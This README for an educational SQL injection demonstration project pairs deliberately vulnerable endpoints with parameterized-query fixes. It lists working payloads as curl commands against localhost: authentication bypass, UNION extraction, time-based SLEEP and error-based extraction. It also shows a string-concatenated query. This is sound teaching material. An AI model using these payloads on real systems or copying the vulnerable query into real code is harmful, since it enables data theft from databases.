# SQL Injection Demonstration

This project demonstrates various types of SQL injection vulnerabilities and how to prevent them using parameterized queries.

## 🚀 Quick Start

### 1. Start the Application

```bash
# Install dependencies
npm install

# Start the database and application
docker-compose up -d

# Wait for database to initialize, then start the app
npm run dev
```

### 2. Run SQL Injection Tests

```bash
# Run the automated SQL injection test suite
npm test
```

## 🔍 Manual Testing

### Basic SQL Injection

**Vulnerable Endpoint:** `/users?search=`

```bash
# Normal query
curl "http://localhost:3000/users?search=admin"

# SQL Injection - bypass authentication
curl "http://localhost:3000/users?search=' OR '1'='1"

# SQL Injection - extract all data
curl "http://localhost:3000/users?search=' OR 1=1 --"

# SQL Injection - UNION attack
curl "http://localhost:3000/users?search=' UNION SELECT id, username, email FROM users --"
```

### Union-based SQL Injection

**Vulnerable Endpoint:** `/search?search=`

```bash
# Normal search
curl "http://localhost:3000/search?search=john"

# Union injection - add malicious data
curl "http://localhost:3000/search?search=' UNION SELECT 1, 'hacked', 'hacked@evil.com' --"

# Union injection - extract database info
curl "http://localhost:3000/search?search=' UNION SELECT NULL, database(), user() --"
```

### Time-based Blind SQL Injection

**Vulnerable Endpoint:** `/login?username=&password=`

```bash
# Normal login attempt
curl "http://localhost:3000/login?username=admin&password=admin"

# Time-based blind injection (will cause 5-second delay)
curl "http://localhost:3000/login?username=' OR SLEEP(5) --&password=anything"
```

### Error-based SQL Injection

**Vulnerable Endpoint:** `/user/:id`

```bash
# Normal user lookup
curl "http://localhost:3000/user/1"

# Error-based injection - extract database version
curl "http://localhost:3000/user/1 AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)"
```

## 🛡️ Secure Endpoints

All secure endpoints use parameterized queries and are protected against SQL injection:

- `/users-safe?search=` - Secure user search
- `/search-safe?search=` - Secure search with LIKE
- `/login-safe?username=&password=` - Secure login
- `/user-safe/:id` - Secure user lookup

## 📚 SQL Injection Types Demonstrated

### 1. **Basic SQL Injection**
- **Vulnerability:** Direct string concatenation in SQL queries
- **Attack:** Use `' OR '1'='1` to bypass authentication
- **Prevention:** Use parameterized queries

### 2. **Union-based SQL Injection**
- **Vulnerability:** UNION clauses allow data extraction
- **Attack:** Use `UNION SELECT` to extract data from other tables
- **Prevention:** Validate and sanitize input, use parameterized queries

### 3. **Time-based Blind SQL Injection**
- **Vulnerability:** No direct error messages, but timing can reveal information
- **Attack:** Use `SLEEP()` functions to cause delays
- **Prevention:** Use parameterized queries, implement rate limiting

### 4. **Error-based SQL Injection**
- **Vulnerability:** Database errors reveal information
- **Attack:** Force database errors to extract version, schema info
- **Prevention:** Use parameterized queries, proper error handling

## 🔧 Code Examples

### ❌ Vulnerable Code
```javascript
// DON'T DO THIS - Vulnerable to SQL injection
const query = `SELECT * FROM users WHERE username = '${search}'`;
const [rows] = await db.query(query);
```

### ✅ Secure Code
```javascript
// DO THIS - Protected against SQL injection
const query = `SELECT * FROM users WHERE username = ?`;
const [rows] = await db.execute(query, [search]);
```

## 🎯 Learning Objectives

After running this demonstration, you should understand:

1. **How SQL injection works** - Direct string concatenation vulnerabilities
2. **Different attack vectors** - Union, time-based, error-based injections
3. **Impact of SQL injection** - Data theft, authentication bypass, data manipulation
4. **Prevention techniques** - Parameterized queries, input validation
5. **Best practices** - Always use prepared statements, validate input

## 🚨 Security Warning

⚠️ **This is a demonstration project only!** 
- Never use this code in production
- The vulnerable endpoints are intentionally insecure
- Always use parameterized queries in real applications

## 📖 Additional Resources

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [MySQL Prepared Statements Documentation](https://dev.mysql.com/doc/refman/8.0/en/sql-prepared-statements.html)
- [Node.js mysql2 Documentation](https://github.com/sidorares/node-mysql2)

## 🛠️ Troubleshooting

### Database Connection Issues
```bash
# Check if database is running
docker-compose ps

# View database logs
docker-compose logs db

# Restart database
docker-compose restart db
```

### Application Issues
```bash
# Check application logs
npm run dev

# Install missing dependencies
npm install
```

## 📝 Test Results

When you run `npm test`, you'll see:
- ✅ Successful attacks on vulnerable endpoints
- ❌ Failed attacks on secure endpoints
- Detailed payloads and responses
- Color-coded output for easy reading

This demonstrates the effectiveness of parameterized queries in preventing SQL injection attacks.

